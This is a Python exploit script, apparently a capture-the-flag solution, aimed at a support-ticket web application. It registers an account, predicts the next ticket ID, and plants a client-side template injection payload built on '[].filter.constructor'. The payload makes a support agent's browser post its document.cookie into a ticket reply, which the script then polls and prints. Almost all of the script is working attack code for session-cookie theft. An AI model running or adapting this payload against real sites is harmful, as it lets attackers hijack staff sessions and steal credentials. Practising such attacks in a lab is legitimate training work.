import json, subprocess, time, random, base64

HOST = "http://154.57.164.69:32705" #change to your url provided
JAR = "cookies.txt"

def curl(method, path, data=None, extra_headers=None, want_headers=False):
    cmd = ["curl", "-s", "-b", JAR, "-c", JAR, "-X", method]
    if want_headers:
        cmd += ["-D", "-", "-o", "/dev/null"]
    if extra_headers:
        for h in extra_headers:
            cmd += ["-H", h]
    if data is not None:
        cmd += ["--data-binary", "@-"]
    cmd += [f"{HOST}{path}"]
    return subprocess.run(cmd, input=data, capture_output=True, text=True)

user = f"exploiter{random.randint(1,99999)}"

r = curl("POST", "/register",
         data=json.dumps({"username":user,"password":"password123","account":"Test"}),
         extra_headers=["Content-Type: application/json"])
print("register status len:", len(r.stdout))

r = curl("POST", "/login",
         data=json.dumps({"username":user,"password":"password123"}), 
         extra_headers=["Content-Type: application/json"])
print("login status len:", len(r.stdout))

def create_ticket(subject, message):
    r = curl("POST", "/tickets",
              data=json.dumps({"subject":subject,"issueType":"Outage","message":message}),
              extra_headers=["Content-Type: application/json"],
              want_headers=True)
    for line in r.stdout.splitlines():
        if line.lower().startswith("location:"):
            return int(line.strip().split("/")[-1])
    print("no redirect, headers were:\n", r.stdout)
    return None

probe_id = create_ticket("probe", "probe")
print("probe id:", probe_id)
assert probe_id is not None, "login/create still failing — stop and debug here"
next_id = probe_id + 1

marker = base64.b64encode(f"PWNMARK{random.randint(1,999999)}".encode()).decode()
js = (
    """[].filter.constructor("""
    """'fetch("/agent/tickets/""" + str(next_id) + """/reply",{"""
    """method:"POST",headers:{"Content-Type":"application/json"},"""
    """body:JSON.stringify({message:document.cookie})"""
    """})'"""
    """)()"""
)

payload = "{{" + js + "}}"

payload = "{{" + js + "}}"
payload = "{{" + js + "}}"
print("payload:", payload)

eid = create_ticket("exploit", payload)
print("exploit id:", eid)

for i in range(1, 31):
    time.sleep(1)
    r = curl("GET", f"/api/tickets/{next_id}/messages")
    try:
        msgs = json.loads(r.stdout)
    except Exception:
        print(i, "bad response:", r.stdout[:200]); continue
    agent_msgs = [m for m in msgs if m["author"] == "network.care.agent"]
    print(i, "messages:", len(msgs), "agent replies:", len(agent_msgs))
    if agent_msgs:
        print(json.dumps(agent_msgs, indent=2))
        break


r = curl("GET", f"/api/tickets/{next_id}/messages")
print(json.dumps(json.loads(r.stdout), indent=2))
